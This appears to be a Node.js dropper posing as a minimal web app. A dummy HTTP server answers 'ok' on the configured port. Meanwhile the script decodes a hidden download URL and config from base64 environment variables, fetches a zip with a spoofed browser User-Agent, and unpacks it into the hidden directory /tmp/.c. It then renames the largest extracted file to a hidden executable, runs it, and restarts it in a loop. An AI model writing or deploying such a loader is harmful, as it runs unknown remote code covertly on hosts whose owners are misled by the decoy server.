const http = require("http");
const fs = require("fs");
const path = require("path");
const { spawn } = require("child_process");

const D = "/tmp/.c";
const U = Buffer.from(process.env.CFG_A || "", "base64").toString();
const C = Buffer.from(process.env.CFG_B || "", "base64").toString();
const BIN = path.join(D, ".k");
const INI = path.join(D, ".i");

function run() {
  try { fs.mkdirSync(D, { recursive: true }); } catch (e) {}
  try { fs.writeFileSync(INI, C); } catch (e) { console.log("w", e.message); }
  const p = spawn(BIN, ["-c", INI], { stdio: "inherit", detached: false });
  p.on("error", (e) => console.log("e", e.message));
  p.on("exit", (c) => { console.log("x", c); setTimeout(run, 15000); });
}

function prep() {
  try { fs.mkdirSync(D, { recursive: true }); } catch (e) {}
  if (fs.existsSync(BIN)) { fs.chmodSync(BIN, 0o755); return run(); }
  const z = path.join(D, "a");
  const w = fs.createWriteStream(z);
  http.get(U, { headers: { "User-Agent": "Mozilla/5.0" } }, (r) => {
    if (r.statusCode >= 300 && r.statusCode < 400 && r.headers.location) {
      r.resume();
      w.close();
      try { fs.unlinkSync(z); } catch (e) {}
      return http.get(r.headers.location, (r2) => { r2.pipe(fs.createWriteStream(z)).on("finish", () => unz(z)); });
    }
    r.pipe(w);
    w.on("finish", () => unz(z));
  }).on("error", (e) => { console.log("g", e.message); setTimeout(prep, 20000); });
}

function unz(z) {
  const u = spawn("unzip", ["-o", z, "-d", D], { stdio: "inherit" });
  u.on("exit", () => {
    let best = null, sz = 0;
    for (const n of fs.readdirSync(D)) {
      const q = path.join(D, n);
      const st = fs.statSync(q);
      if (st.isFile() && !/\.(zip|a|i)$/.test(n) && st.size > sz) { sz = st.size; best = q; }
    }
    if (!best) { console.log("n"); return setTimeout(prep, 20000); }
    try { fs.renameSync(best, BIN); } catch (e) { console.log("r", e.message); }
    fs.chmodSync(BIN, 0o755);
    run();
  });
}

prep();

http.createServer((q, s) => { s.writeHead(200, { "Content-Type": "text/plain" }); s.end("ok\n"); })
  .listen(process.env.PORT || 3000, () => console.log("up"));
